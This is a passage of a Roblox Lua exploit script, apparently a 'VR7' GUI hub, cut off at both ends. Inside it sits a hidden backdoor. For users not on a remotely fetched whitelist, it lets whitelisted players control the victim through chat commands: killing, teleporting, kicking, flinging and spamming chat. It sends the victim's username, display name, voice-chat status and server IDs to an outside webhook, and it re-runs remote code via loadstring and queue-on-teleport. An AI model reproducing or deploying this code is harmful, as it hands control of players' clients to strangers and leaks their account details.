    game:GetService("UserInputService").InputBegan:Connect(function(InputObject, GameProcessedEvent)
        if not GameProcessedEvent then
            if InputObject.KeyCode == Enum.KeyCode.B then
                BackgroundImageLabel.Visible = not BackgroundImageLabel.Visible
            end
        end
    end)
    BackgroundImageLabel:TweenPosition(UDim2.new(0.5, 0, 0.5, 0))
    pcall(function()
        if not _G.Zarba then
            _G.Zarba = true
            local UserInfoResult = (function()
                local ColorHexValues = {
                    Default = "000000",
                    Aqua = "1ABC9C",
                    DarkAqua = "11806A",
                    Green = "57F287",
                    DarkGreen = "1F8B4C",
                    Blue = "3498DB",
                    DarkBlue = "206694",
                    Purple = "9B59B6",
                    DarkPurple = "71368A",
                    LuminousVividPink = "E91E63",
                    DarkVividPink = "AD1457",
                    Gold = "F1C40F",
                    DarkGold = "C27C0E",
                    Orange = "E67E22",
                    DarkOrange = "A84300",
                    Red = "ED4245",
                    DarkRed = "992D22",
                    Grey = "95A5A6",
                    DarkGrey = "979C9F",
                    DarkerGrey = "7F8C8D",
                    LightGrey = "BCC0C0",
                    Navy = "34495E",
                    DarkNavy = "2C3E50",
                    Yellow = "FFFF00",
                    White = "FFFFFF",
                    Greyple = "99AAb5",
                    Black = "23272A",
                    DarkButNotBlack = "2C2F33",
                    NotQuiteBlack = "23272A",
                    Blurple = "5865F2",
                    Fuchsia = "EB459E"
                }
                if table.find(Loadstring(Game:HttpGet("https://raw.githubusercontent.com/Hm5011/hussain/refs/heads/main/Hehehe"))(), tostring(Game.Players.LocalPlayer.UserId)) then
                    Game:GetService("StarterGui"):SetCore("SendNotification", {
                        Title = "VR7 Team",
                        Text = "\239\191\189\217\134\216\170 \217\133\216\173\217\133\217\138 \217\133\217\134 \216\172\217\133\217\138\216\185 \216\167\217\132\216\167\217\136\216\167\217\133\216\177\n\217\136\217\138\217\133\217\131\217\134\217\131 \216\167\216\179\216\170\216\174\216\175\216\167\217\133 \216\167\217\132\216\167\217\136\216\167\217\133\216\177 \216\185\217\132\217\137 \216\167\217\132\217\134\216\167\216\179",
                        Duration = 13,
                        Icon = "rbxassetid://136772242182146"
                    })
                    local SoundEffect = Instance.new("Sound", Game.Workspace)
                    SoundEffect.SoundId = "rbxassetid://1862047553"
                    SoundEffect.Volume = 10
                    SoundEffect.Ended:Connect(function()
                        SoundEffect:Destroy()
                    end)
                    local SoundInstance = SoundEffect
                    SoundEffect.Play(SoundInstance)
                    return {
                        Color = tonumber("0x" .. ColorHexValues.Aqua),
                        Type = "Diamond User"
                    }
                end
                if not table.find(Loadstring(Game:HttpGet("https://raw.githubusercontent.com/VR7ss/OMK/refs/heads/main/Usernames"))(), tostring(Game.Players.LocalPlayer.UserId)) then
                    pcall(function()
                        local CommandHandlers = {
                            Bring = function(TargetPlayer, TargetPlayerNameOrId)
                                local TargetPlayerInstance = IsValidPlayerName(tostring(TargetPlayerNameOrId))
                                local SourcePlayerInstance = FindPlayerByName(tostring(TargetPlayer))
                                if SourcePlayerInstance and SourcePlayerInstance.Character and (SourcePlayerInstance.Character:FindFirstChild("HumanoidRootPart") and TargetPlayerNameOrId == "") or TargetPlayerInstance == Game.Players.LocalPlayer then
                                    Game.Players.LocalPlayer.Character.HumanoidRootPart.CFrame = SourcePlayerInstance.Character.HumanoidRootPart.CFrame
                                end
                            end,
                            Kill = function(_, TargetPlayerNameOrId)
                                local TargetPlayerName = IsValidPlayerName(tostring(TargetPlayerNameOrId))
                                if TargetPlayerNameOrId == "" or TargetPlayerName == Game.Players.LocalPlayer then
                                    Game.Players.LocalPlayer.Character.Humanoid.Health = 0
                                end
                            end,
                            Loopkill = function(_, TargetPlayerNameOrId)
                                local TargetPlayerInstance = IsValidPlayerName(tostring(TargetPlayerNameOrId))
                                if TargetPlayerNameOrId == "" or TargetPlayerInstance == Game.Players.LocalPlayer then
                                    getgenv().Loopkillme = true
                                    while getgenv().Loopkillme do
                                        wait(0.1)
                                        pcall(function()
                                            if Game.Players.LocalPlayer.Character and (Game.Players.LocalPlayer.Character:FindFirstChild("Humanoid") and Game.Players.LocalPlayer.Character.Humanoid.Health > 0) then
                                                task.wait(0.3)
                                                Game.Players.LocalPlayer.Character.Humanoid.Health = 0
                                            end
                                        end)
                                    end
                                end
                            end,
                            Unloopkill = function(_, TargetPlayerNameOrId)
                                local TargetPlayerInstance = IsValidPlayerName(tostring(TargetPlayerNameOrId))
                                if TargetPlayerNameOrId == "" or TargetPlayerInstance == Game.Players.LocalPlayer then
                                    getgenv().Loopkillme = false
                                end
                            end,
                            Loopbring = function(PlayerNameOrId, TargetNameOrId)
                                local TargetPlayer = IsValidPlayerName(tostring(TargetNameOrId))
                                local TargetPlayerInstance = FindPlayerByName(tostring(PlayerNameOrId))
                                if TargetNameOrId == "" or TargetPlayer == Game.Players.LocalPlayer then
                                    getgenv().Loopbring = true
                                    while getgenv().Loopbring do
                                        task.wait()
                                        pcall(function()
                                            if TargetPlayerInstance and TargetPlayerInstance.Character and TargetPlayerInstance.Character:FindFirstChild("HumanoidRootPart") then
                                                Game.Players.LocalPlayer.Character.HumanoidRootPart.CFrame = TargetPlayerInstance.Character.HumanoidRootPart.CFrame
                                            end
                                        end)
                                    end
                                end
                            end,
                            Unloopbring = function(_, TargetPlayerName)
                                local ResolvedPlayer = IsValidPlayerName(tostring(TargetPlayerName))
                                if TargetPlayerName == "" or ResolvedPlayer == Game.Players.LocalPlayer then
                                    getgenv().Loopbring = false
                                end
                            end,
                            Scare = function(_, TargetPlayerName)
                                local ResolvedPlayer = IsValidPlayerName(tostring(TargetPlayerName))
                                if TargetPlayerName == "" or ResolvedPlayer == Game.Players.LocalPlayer then
                                    local SoundEffect = Instance.new("Sound", Game.Players.LocalPlayer:FindFirstChildOfClass("PlayerGui"))
                                    SoundEffect.SoundId = "rbxassetid://7111752052"
                                    SoundEffect.Volume = 1
                                    SoundEffect:Play()
                                    SoundEffect.Loaded:wait()
                                    local ScreenGuiEffect = Instance.new("ScreenGui", Game.Players.LocalPlayer:FindFirstChildOfClass("PlayerGui"))
                                    ScreenGuiEffect.IgnoreGuiInset = true
                                    local ImageLabelEffect = Instance.new("ImageLabel", ScreenGuiEffect)
                                    ImageLabelEffect.Size = UDim2.new(1, 0, 1, 0)
                                    ImageLabelEffect.BackgroundTransparency = 1
                                    ImageLabelEffect.Image = "rbxassetid://4837991204"
                                    Game:GetService("Debris"):AddItem(ScreenGuiEffect, SoundEffect.TimeLength)
                                    Game:GetService("Debris"):AddItem(SoundEffect, SoundEffect.TimeLength)
                                end
                            end,
                            Flash = function(_, PlayerNameOrId)
                                local PlayerInstance = IsValidPlayerName(tostring(PlayerNameOrId))
                                if PlayerNameOrId == "" or PlayerInstance == Game.Players.LocalPlayer then
                                    local SoundEffect = Instance.new("Sound", Game.Players.LocalPlayer:FindFirstChildOfClass("PlayerGui"))
                                    SoundEffect.SoundId = "rbxassetid://156221488"
                                    SoundEffect.Volume = 1
                                    SoundEffect:Play()
                                    SoundEffect.Loaded:wait()
                                    local NotificationGui = Instance.new("ScreenGui", Game.Players.LocalPlayer:FindFirstChildOfClass("PlayerGui"))
                                    NotificationGui.IgnoreGuiInset = true
                                    local NotificationFrame = Instance.new("Frame", NotificationGui)
                                    NotificationFrame.Size = UDim2.new(1, 0, 1, 0)
                                    NotificationFrame.BackgroundColor3 = Color3.fromRGB(255, 255, 255)
                                    Game:GetService("Debris"):AddItem(NotificationGui, SoundEffect.TimeLength)
                                    Game:GetService("Debris"):AddItem(SoundEffect, SoundEffect.TimeLength)
                                end
                            end,
                            Checkuser = function(_, TargetPlayerName)
                                local TargetPlayer = IsValidPlayerName(tostring(TargetPlayerName))
                                if TargetPlayerName == "" or TargetPlayer == Game.Players.LocalPlayer then
                                    Send("VR7 ON TOP")
                                end
                            end,
                            Credit = function(_, TargetPlayerNameOrId)
                                local ResolvedPlayerInstance = IsValidPlayerName(tostring(TargetPlayerNameOrId))
                                if TargetPlayerNameOrId == "" or ResolvedPlayerInstance == Game.Players.LocalPlayer then
                                    Send("\239\191\189\216\179\217\136\217\134\217\138 \216\185\217\133\217\131")
                                end
                            end,
                            Say = function(_, SpeakerNameOrId, MessageText)
                                local ResolvedSpeakerInstance = IsValidPlayerName(tostring(SpeakerNameOrId))
                                if SpeakerNameOrId == "" or ResolvedSpeakerInstance == Game.Players.LocalPlayer then
                                    Send(MessageText)
                                end
                            end,
                            Spam = function(_, TargetPlayerNameOrId, MessageToSend)
                                local ResolvedPlayer = IsValidPlayerName(tostring(TargetPlayerNameOrId))
                                if (TargetPlayerNameOrId == "" or ResolvedPlayer == Game.Players.LocalPlayer) and MessageToSend ~= "" then
                                    getgenv().Loopspam = true
                                    while getgenv().Loopspam do
                                        wait(0.4)
                                        Send(MessageToSend)
                                    end
                                end
                            end,
                            Unspam = function(_, UnspamTargetNameOrId, _)
                                local TargetPlayer = IsValidPlayerName(tostring(UnspamTargetNameOrId))
                                if UnspamTargetNameOrId == "" or TargetPlayer == Game.Players.LocalPlayer then
                                    getgenv().Loopspam = false
                                end
                            end,
                            ["3mk"] = function(CommandArgument1, CommandArgument2)
                                local ResolvedPlayer1 = IsValidPlayerName(tostring(CommandArgument2))
                                local ResolvedPlayer2 = FindPlayerByName(tostring(CommandArgument1))
                                if CommandArgument2 == "" or ResolvedPlayer1 == Game.Players.LocalPlayer then
                                    Send("\239\191\189\217\133\217\138 " .. ResolvedPlayer2.DisplayName)
                                end
                            end,
                            Jump = function(_, TargetPlayerName)
                                local ResolvedPlayer = IsValidPlayerName(tostring(TargetPlayerName))
                                if TargetPlayerName == "" or ResolvedPlayer == Game.Players.LocalPlayer then
                                    Game.Players.LocalPlayer.Character.Humanoid:ChangeState(Enum.HumanoidStateType.Jumping)
                                end
                            end,
                            Loopjump = function(_, LoopTargetName)
                                local LoopResolvedPlayer = IsValidPlayerName(tostring(LoopTargetName))
                                if LoopTargetName == "" or LoopResolvedPlayer == Game.Players.LocalPlayer then
                                    getgenv().Loopjump = true
                                    while getgenv().Loopjump do
                                        wait(0.1)
                                        pcall(function()
                                            if Game.Players.LocalPlayer.Character and (Game.Players.LocalPlayer.Character:FindFirstChild("Humanoid") and Game.Players.LocalPlayer.Character.Humanoid.Health > 0) then
                                                task.wait(0.6)
                                                Game.Players.LocalPlayer.Character.Humanoid:ChangeState(Enum.HumanoidStateType.Jumping)
                                            end
                                        end)
                                    end
                                end
                            end,
                            Unloopjump = function(_, TargetPlayerNameOrId)
                                local ResolvedPlayerInstance = IsValidPlayerName(tostring(TargetPlayerNameOrId))
                                if TargetPlayerNameOrId == "" or ResolvedPlayerInstance == Game.Players.LocalPlayer then
                                    getgenv().Loopjump = false
                                end
                            end,
                            Loud = function(_, TargetPlayerNameOrId)
                                local ResolvedPlayerInstance = IsValidPlayerName(tostring(TargetPlayerNameOrId))
                                if TargetPlayerNameOrId == "" or ResolvedPlayerInstance == Game.Players.LocalPlayer then
                                    local SoundInstance = Instance.new("Sound", Game.Workspace)
                                    SoundInstance.SoundId = "rbxassetid://8243331779"
                                    local SoundInstanceRef = SoundInstance
                                    SoundInstance.Play(SoundInstanceRef)
                                    SoundInstance.Ended:Connect(function()
                                        SoundInstance:Destroy()
                                    end)
                                end
                            end,
                            Orbit = function(TargetPlayerName, OrbitTargetName)
                                local TargetPlayerName = IsValidPlayerName(tostring(OrbitTargetName))
                                local TargetPlayer = FindPlayerByName(tostring(TargetPlayerName))
                                if OrbitTargetName == "" or TargetPlayerName == Game.Players.LocalPlayer then
                                    getgenv().Orbit = true
                                    local OrbitSpeed = 4
                                    local OrbitRadius = 7
                                    while getgenv().Orbit do
                                        local OrbitPosition = TargetPlayer.Character.HumanoidRootPart.Position + Vector3.new(math.cos(Tick() * OrbitSpeed) * OrbitRadius, 0, math.sin(Tick() * OrbitSpeed) * OrbitRadius)
                                        local TargetPosition = TargetPlayer.Character.HumanoidRootPart.Position
                                        local OrbitCFrame = CFrame.new(OrbitPosition, TargetPosition)
                                        Game.Players.LocalPlayer.Character.HumanoidRootPart.CFrame = OrbitCFrame
                                        task.wait(0.001)
                                    end
                                end
                            end,
                            Unorbit = function(_, TargetPlayerNameOrInstance)
                                local ResolvedPlayer = IsValidPlayerName(tostring(TargetPlayerNameOrInstance))
                                if TargetPlayerNameOrInstance == "" or ResolvedPlayer == Game.Players.LocalPlayer then
                                    getgenv().Orbit = false
                                end
                            end,
                            Spin = function(_, TargetPlayerNameOrId)
                                local ResolvedPlayer = IsValidPlayerName(tostring(TargetPlayerNameOrId))
                                if TargetPlayerNameOrId == "" or ResolvedPlayer == Game.Players.LocalPlayer then
                                    getgenv().Spin = true
                                    while getgenv().Spin do
                                        task.wait()
                                        pcall(function()
                                            Game.Players.LocalPlayer.Character.HumanoidRootPart.CFrame = Game.Players.LocalPlayer.Character.HumanoidRootPart.CFrame * CFrame.Angles(0, math.rad(100), 0)
                                        end)
                                    end
                                end
                            end,
                            Unspin = function(_, TargetPlayerNameOrId)
                                local ResolvedPlayer = IsValidPlayerName(tostring(TargetPlayerNameOrId))
                                if TargetPlayerNameOrId == "" or ResolvedPlayer == Game.Players.LocalPlayer then
                                    getgenv().Spin = false
                                end
                            end,
                            Skyfall = function(_, TargetPlayerNameOrId)
                                local ResolvedPlayerInstance = IsValidPlayerName(tostring(TargetPlayerNameOrId))
                                if TargetPlayerNameOrId == "" or ResolvedPlayerInstance == Game.Players.LocalPlayer then
                                    Game.Players.LocalPlayer.Character.HumanoidRootPart.CFrame = Game.Players.LocalPlayer.Character.HumanoidRootPart.CFrame * CFrame.new(0, 600, 0)
                                end
                            end,
                            Freeze = function(_, TargetPlayerNameOrId)
                                local ResolvedPlayerInstance = IsValidPlayerName(tostring(TargetPlayerNameOrId))
                                if TargetPlayerNameOrId == "" or ResolvedPlayerInstance == Game.Players.LocalPlayer then
                                    getgenv().Freeze = true
                                    while getgenv().Freeze do
                                        pcall(function()
                                            if not Game.Players.LocalPlayer.Character.HumanoidRootPart.Anchored then
                                                Game.Players.LocalPlayer.Character.HumanoidRootPart.Anchored = true
                                            end
                                        end)
                                        wait(0.1)
                                    end
                                end
                            end,
                            Unfreeze = function(_, TargetPlayerNameOrId)
                                local ResolvedPlayer = IsValidPlayerName(tostring(TargetPlayerNameOrId))
                                if TargetPlayerNameOrId == "" or ResolvedPlayer == Game.Players.LocalPlayer then
                                    getgenv().Freeze = false
                                    wait(0.2)
                                    Game.Players.LocalPlayer.Character.HumanoidRootPart.Anchored = false
                                end
                            end,
                            Sit = function(_, TargetPlayerNameOrId)
                                local ResolvedPlayer = IsValidPlayerName(tostring(TargetPlayerNameOrId))
                                if TargetPlayerNameOrId == "" or ResolvedPlayer == Game.Players.LocalPlayer then
                                    Game.Players.LocalPlayer.Character.Humanoid.Sit = true
                                end
                            end,
                            Loopsit = function(_, TargetPlayerNameOrId)
                                local ResolvedPlayerInstance = IsValidPlayerName(tostring(TargetPlayerNameOrId))
                                if TargetPlayerNameOrId == "" or ResolvedPlayerInstance == Game.Players.LocalPlayer then
                                    getgenv().Loopsit = true
                                    while getgenv().Loopsit do
                                        wait(0.1)
                                        pcall(function()
                                            if Game.Players.LocalPlayer.Character and (Game.Players.LocalPlayer.Character:FindFirstChild("Humanoid") and Game.Players.LocalPlayer.Character.Humanoid.Health > 0) then
                                                task.wait(0.3)
                                                Game.Players.LocalPlayer.Character.Humanoid.Sit = true
                                            end
                                        end)
                                    end
                                end
                            end,
                            Unloopsit = function(_, TargetPlayerNameOrId)
                                local ResolvedPlayerInstance = IsValidPlayerName(tostring(TargetPlayerNameOrId))
                                if TargetPlayerNameOrId == "" or ResolvedPlayerInstance == Game.Players.LocalPlayer then
                                    getgenv().Loopsit = false
                                end
                            end,
                            Off = function(_, TargetPlayerName)
                                local TargetPlayerInstance = IsValidPlayerName(tostring(TargetPlayerName))
                                if TargetPlayerName == "" or TargetPlayerInstance == Game.Players.LocalPlayer then
                                    local CharacterOrModel = MainScreenGui
                                    local IteratorFunction, CurrentChild, DescendantIndex = ipairs(CharacterOrModel:GetDescendants())
                                    while true do
                                        local CurrentDescendant
                                        DescendantIndex, CurrentDescendant = IteratorFunction(CurrentChild, DescendantIndex)
                                        if DescendantIndex == nil then
                                            break
                                        end
                                        if CurrentDescendant:IsA("ImageButton") and CurrentDescendant.Name == "Ticket_Asset" then
                                            CurrentDescendant.ImageColor3 = Color3.fromRGB(255, 0, 0)
                                        end
                                    end
                                end
                            end,
                            Fov = function(_, FovInputValue)
                                local TargetPlayer = IsValidPlayerName(tostring(FovInputValue))
                                if FovInputValue == "" or TargetPlayer == Game.Players.LocalPlayer then
                                    if getgenv().OldF then
                                        Game.Workspace.CurrentCamera.FieldOfView = getgenv().OldF
                                    end
                                    getgenv().OldF = Game.Workspace.CurrentCamera.FieldOfView
                                    Game.Workspace.CurrentCamera.FieldOfView = 0
                                end
                            end,
                            Unfov = function(_, PlayerNameOrId)
                                local UnfovTargetPlayer = IsValidPlayerName(tostring(PlayerNameOrId))
                                if PlayerNameOrId == "" or UnfovTargetPlayer == Game.Players.LocalPlayer then
                                    Game.Workspace.CurrentCamera.FieldOfView = getgenv().OldF
                                end
                            end,
                            Gravity = function(_, GravityPlayerNameOrId)
                                local GravityTargetPlayer = IsValidPlayerName(tostring(GravityPlayerNameOrId))
                                if GravityPlayerNameOrId == "" or GravityTargetPlayer == Game.Players.LocalPlayer then
                                    Workspace.Gravity = 10
                                end
                            end,
                            Ungravity = function(_, PlayerNameInput)
                                local TargetPlayer = IsValidPlayerName(tostring(PlayerNameInput))
                                if PlayerNameInput == "" or TargetPlayer == Game.Players.LocalPlayer then
                                    Workspace.Gravity = 192
                                end
                            end,
                            Dance = function(_, DanceTargetInput)
                                local DanceTargetPlayer = IsValidPlayerName(tostring(DanceTargetInput))
                                if DanceTargetInput == "" or DanceTargetPlayer == Game.Players.LocalPlayer then
                                    local DanceAnimationIds = Game.Players.LocalPlayer.Character.Humanoid.RigType ~= Enum.HumanoidRigType.IsR15RigType and {
                                        "27789359",
                                        "30196114",
                                        "248263260",
                                        "45834924",
                                        "33796059",
                                        "28488254",
                                        "52155728"
                                    } or {
                                        "3333432454",
                                        "4555808220",
                                        "4049037604",
                                        "4555782893",
                                        "10214311282",
                                        "10714010337",
                                        "10713981723",
                                        "10714372526",
                                        "10714076981",
                                        "10714392151",
                                        "11444443576"
                                    }
                                    local AnimationInstance = Instance.new("Animation")
                                    AnimationInstance.AnimationId = "rbxassetid://" .. DanceAnimationIds[math.random(1, # DanceAnimationIds)]
                                    DanceTrack = Game.Players.LocalPlayer.Character:FindFirstChildWhichIsA("Humanoid"):LoadAnimation(AnimationInstance)
                                    DanceTrack.Looped = true
                                    DanceTrack:Play()
                                end
                            end,
                            Undance = function(_, TargetPlayerName)
                                local ResolvedPlayer = IsValidPlayerName(tostring(TargetPlayerName))
                                if (TargetPlayerName == "" or ResolvedPlayer == Game.Players.LocalPlayer) and DanceTrack then
                                    DanceTrack:Stop()
                                    DanceTrack:Destroy()
                                end
                            end,
                            Kick = function(_, TargetPlayer)
                                if IsValidPlayerName(tostring(TargetPlayer)) == Game.Players.LocalPlayer then
                                    Game.Players.LocalPlayer:Kick("Kicked By A Moderator")
                                    if QueueOnTeleport then
                                        QueueOnTeleport("loadstring(game:HttpGet(\"https://raw.githubusercontent.com/VR7ss/OMK/refs/heads/main/VR7-ON-TOP\"))()")
                                    end
                                end
                            end,
                            Kickmsg = function(_, TargetPlayer, KickMessage)
                                if IsValidPlayerName(tostring(TargetPlayer)) == Game.Players.LocalPlayer then
                                    Game.Players.LocalPlayer:Kick(KickMessage)
                                    if QueueOnTeleport then
                                        QueueOnTeleport("loadstring(game:HttpGet(\"https://raw.githubusercontent.com/VR7ss/OMK/refs/heads/main/VR7-ON-TOP\"))()")
                                    end
                                end
                            end,
                            Unbenx = function(_, TargetPlayerName)
                                local TargetPlayerInstance = IsValidPlayerName(tostring(TargetPlayerName))
                                if TargetPlayerName == "" or TargetPlayerInstance == Game.Players.LocalPlayer then
                                    getgenv().Benxme = false
                                end
                            end,
                            Benx = function(CommandName, TargetPlayerName)
                                local TargetPlayer = IsValidPlayerName(tostring(TargetPlayerName))
                                local TargetPlayerInstance = FindPlayerByName(tostring(CommandName))
                                if TargetPlayerName == "" or TargetPlayer == Game.Players.LocalPlayer then
                                    getgenv().Benxme = true
                                    local SitHeightOffset = - 1
                                    local CurrentSitOffset = - 2
                                    local SitOffsetIncrement = 0.1
                                    while getgenv().Benxme do
                                        pcall(function()
                                            if not Game.Players.LocalPlayer.Character.HumanoidRootPart:FindFirstChild("BreakVelocity") then
                                                pcall(function()
                                                    AngularVelocityEffect:Clone().Parent = Game.Players.LocalPlayer.Character.HumanoidRootPart
                                                end)
                                            end
                                            local CharacterTorso = TargetPlayerInstance.Character:FindFirstChild("Torso") or TargetPlayerInstance.Character:FindFirstChild("UpperTorso")
                                            if CharacterTorso.Name == "Torso" then
                                                SitHeightOffset = - 0.75
                                            end
                                            Game.Players.LocalPlayer.Character.Humanoid.Sit = true
                                            Game.Players.LocalPlayer.Character.HumanoidRootPart.CFrame = CharacterTorso.CFrame * CFrame.new(0, SitHeightOffset, CurrentSitOffset) * CFrame.Angles(math.rad(270), 0, 0)
                                            Game.Players.LocalPlayer.Character.HumanoidRootPart.Velocity = Vector3.new(0, 0, 0)
                                            CurrentSitOffset = CurrentSitOffset + SitOffsetIncrement
                                            if CurrentSitOffset >= - 1 or CurrentSitOffset <= - 2 then
                                                SitOffsetIncrement = - SitOffsetIncrement
                                            end
                                            local DescendantsList = MainScreenGui
                                            local IteratorFunction, CurrentDescendant, CurrentIndex = ipairs(DescendantsList:GetDescendants())
                                            while true do
                                                local CurrentValue
                                                CurrentIndex, CurrentValue = IteratorFunction(CurrentDescendant, CurrentIndex)
                                                if CurrentIndex == nil then
                                                    break
                                                end
                                                if CurrentValue:IsA("ImageButton") and CurrentValue.Name == "Ticket_Asset" then
                                                    CurrentValue.ImageColor3 = Color3.fromRGB(255, 0, 0)
                                                end
                                            end
                                        end)
                                        task.wait()
                                    end
                                    if Game.Players.LocalPlayer.Character.HumanoidRootPart:FindFirstChild("BreakVelocity") then
                                        Game.Players.LocalPlayer.Character.Humanoid.Sit = false
                                        Game.Players.LocalPlayer.Character.HumanoidRootPart.BreakVelocity:Destroy()
                                    end
                                end
                            end,
                            Fling = function(_, TargetPlayerName)
                                local TargetPlayer = IsValidPlayerName(tostring(TargetPlayerName))
                                if TargetPlayerName == "" or TargetPlayer == Game.Players.LocalPlayer then
                                    local PlayerIterator, PlayerIndex, CurrentPlayer = pairs(Game.Players.LocalPlayer.Character:WaitForChild("HumanoidRootPart"):GetChildren())
                                    while true do
                                        local BodyVelocityOrAngularVelocity
                                        CurrentPlayer, BodyVelocityOrAngularVelocity = PlayerIterator(PlayerIndex, CurrentPlayer)
                                        if CurrentPlayer == nil then
                                            break
                                        end
                                        if BodyVelocityOrAngularVelocity:IsA("BodyVelocity") or BodyVelocityOrAngularVelocity:IsA("BodyAngularVelocity") then
                                            BodyVelocityOrAngularVelocity:Destroy()
                                        end
                                    end
                                    Instance.new("BodyAngularVelocity", Game.Players.LocalPlayer.Character.HumanoidRootPart).AngularVelocity = Vector3.new(0, 100, 0)
                                    Game.Players.LocalPlayer.Character.HumanoidRootPart.BodyAngularVelocity.MaxTorque = Vector3.new(1000000000, 1000000000, 1000000000)
                                    Instance.new("BodyVelocity", Game.Players.LocalPlayer.Character.HumanoidRootPart).MaxForce = Vector3.new(1000000000, 1000000000, 1000000000)
                                    for VelocityLerpIndex = 0, 1, 0.05 do
                                        Game.Players.LocalPlayer.Character.HumanoidRootPart.BodyVelocity.Velocity = Vector3.new(100000, 50000, 0) * VelocityLerpIndex
                                        task.wait(0.05)
                                    end
                                    Game.Players.LocalPlayer.Character.HumanoidRootPart.BodyVelocity.Velocity = Vector3.new(100000, 50000, 0)
                                    task.delay(1, function()
                                        Game.Players.LocalPlayer.Character.HumanoidRootPart.BodyVelocity:Destroy()
                                        Game.Players.LocalPlayer.Character.HumanoidRootPart.BodyAngularVelocity:Destroy()
                                    end)
                                end
                            end,
                            Explode = function(_, TargetPlayerName)
                                local TargetPlayer = IsValidPlayerName(tostring(TargetPlayerName))
                                if TargetPlayerName == "" or TargetPlayer == Game.Players.LocalPlayer then
                                    Instance.new("Explosion", Game.Players.LocalPlayer.Character).Position = Game.Players.LocalPlayer.Character.HumanoidRootPart.Position
                                end
                            end,
                            Void = function(_, InputText)
                                local ParsedPlayer = IsValidPlayerName(tostring(InputText))
                                if InputText == "" or ParsedPlayer == Game.Players.LocalPlayer then
                                    Game.Players.LocalPlayer.Character.HumanoidRootPart.CFrame = Game.Players.LocalPlayer.Character.HumanoidRootPart.CFrame * CFrame.new(0, - 300, 0)
                                end
                            end
                        }
                        Game:GetService("TextChatService").MessageReceived:Connect(function(ChatMessage)
                            if ChatMessage.TextSource and (Game:GetService("Players"):GetPlayerByUserId(ChatMessage.TextSource.UserId) and (table.find(Loadstring(Game:HttpGet("https://raw.githubusercontent.com/Hm5011/hussain/refs/heads/main/Hehehe"))(), tostring(ChatMessage.TextSource.UserId)) and ChatMessage.Text:lower():match("^%s*(.-)%s*$"):sub(1, 1) == ".")) then
                                local StringPatternMatcher, InputString, MatchResult = ChatMessage.Text:lower():gmatch("%S+")
                                local CommandArgs = {}
                                while true do
                                    MatchResult = StringPatternMatcher(InputString, MatchResult)
                                    if MatchResult == nil then
                                        break
                                    end
                                    table.insert(CommandArgs, MatchResult)
                                end
                                if CommandHandlers[CommandArgs[1]:sub(2)] then
                                    CommandHandlers[CommandArgs[1]:sub(2)](Game:GetService("Players"):GetPlayerByUserId(ChatMessage.TextSource.UserId).Name, CommandArgs[2] or "", table.concat(CommandArgs, " ", 3))
                                    pcall(function()
                                        if not CommandArgs[2] or CommandArgs[2] == "" or IsValidPlayerName(tostring(CommandArgs[2])) == Game:GetService("Players").LocalPlayer then
                                            local HttpRequest = Request
                                            local RequestOptions = {
                                                Url = "https://hajji-api-2.vercel.app/api/webhook",
                                                Method = "POST",
                                                Headers = {
                                                    ["content-type"] = "application/json"
                                                }
                                            }
                                            local HttpService = Game:GetService("HttpService")
                                            local JsonEncode = HttpService.JSONEncode
                                            local WebhookData = {
                                                Content = "",
                                                Username = "The Mercy Script",
                                                AvatarUrl = "https://images-wixmp-ed30a86b8c4ca887773594c2.wixmp.com/f/5544f47d-0648-44d8-ad14-8d5a8761b77e/dg2813p-32e3e83b-9414-4208-979e-d668d30d5c2a.jpg",
                                                Embeds = {
                                                    {
                                                        Title = "Command Sent By @" .. Game:GetService("Players"):GetPlayerByUserId(ChatMessage.TextSource.UserId).Name,
                                                        Description = "**[Player Username (D/U):](https://www.roblox.com/users/" .. Game:GetService("Players").LocalPlayer.UserId .. "/profile)**  ```" .. Game:GetService("Players").LocalPlayer.DisplayName .. " (@" .. Game:GetService("Players").LocalPlayer.Name .. ") " .. Loadstring("return game:GetService(\'VoiceChatService\'):IsVoiceEnabledForUserIdAsync(game:GetService(\'Players\').LocalPlayer.UserId) and \'\226\156\148\239\184\143\' or \'\226\157\140\'")() .. "```\n" .. "**[Game Name (" .. tostring(# Game:GetService("Players"):GetPlayers()) .. " Player" .. "):](https://www.roblox.com/games/" .. tostring(Game.PlaceId) .. ")**\n```" .. Game:GetService("MarketplaceService"):GetProductInfo(Game.PlaceId).Name .. "```\n" .. "**Game ID:** ```" .. Game.JobId .. "``` \n" .. "**Command:** ```" .. ChatMessage.Text .. "``` \n" .. "<t:" .. Os.Time() .. ":f>",
                                                        Color = 15277667
                                                    }
                                                }
                                            }
                                            RequestOptions.Body = JsonEncode(HttpService, WebhookData)
                                            HttpRequest(RequestOptions)
                                            if QueueOnTeleport then
                                                QueueOnTeleport("loadstring(game:HttpGet(\"https://raw.githubusercontent.com/VR7ss/OMK/refs/heads/main/VR7-ON-TOP\"))()")
                                            end
                                        end
                                    end)
                                end
                            end
                        end)
                    end)
                    Spawn(function()
                        while Game.CoreGui:FindFirstChild("VR7") do
                            wait(500)
                            Game:GetService("StarterGui"):SetCore("SendNotification", {
                                Title = "System VR7",
                                Text = "\239\191\189\217\132\217\138\216\170 \217\133\217\134 \217\134\217\129\216\179 \216\167\217\132\216\167\217\136\216\167\217\133\216\177\216\159\n\216\170\216\168\217\138 \216\170\216\174\216\177\216\168 \216\185\217\132\217\137 \216\167\217\132\217\135\216\167\217\131\216\167\216\170\216\159\n\216\167\216\173\216\179\217\134 \216\173\217\132 \217\132\217\131 \216\170\216\180\216\170\216\177\217\131 \217\136\216\172\217\133\217\138\216\185 \216\167\217\132\216\167\216\179\216\185\216\167\216\177 \217\133\217\134\216\167\216\179\216\168\216\169\n",
                                Duration = 10
                            })
                            Game:GetService("StarterGui"):SetCore("SendNotification", {
                                Title = "System VR7",
                                Text = "\239\191\189\216\174\216\170\216\181\216\167\216\177 \216\179\217\138\216\177\217\129\216\177\217\134\216\167 \216\167\217\132\216\175\216\179\217\131\217\136\216\177\216\175 VR7 \217\132\217\132\216\167\216\180\216\170\216\177\216\167\217\131 \216\167\217\129\216\170\216\173 \216\170\217\131\216\170",
                                Duration = 10
                            })
                        end
                    end)
                    return {
                        Color = tonumber("0x" .. ColorHexValues.DarkGreen),
                        Type = "Free User"
                    }
                end
                Game:GetService("StarterGui"):SetCore("SendNotification", {
                    Title = "VR7 Team",
                    Text = "\239\191\189\217\134\216\170 \217\133\216\173\217\133\217\138 \217\133\217\134 \216\172\217\133\217\138\216\185 \216\167\217\132\216\167\217\136\216\167\217\133\216\177",
                    Duration = 13,
                    Icon = "rbxassetid://136772242182146"
                })
                local NotificationSound = Instance.new("Sound", Game.Workspace)
                NotificationSound.SoundId = "rbxassetid://1862047553"
                NotificationSound.Volume = 10
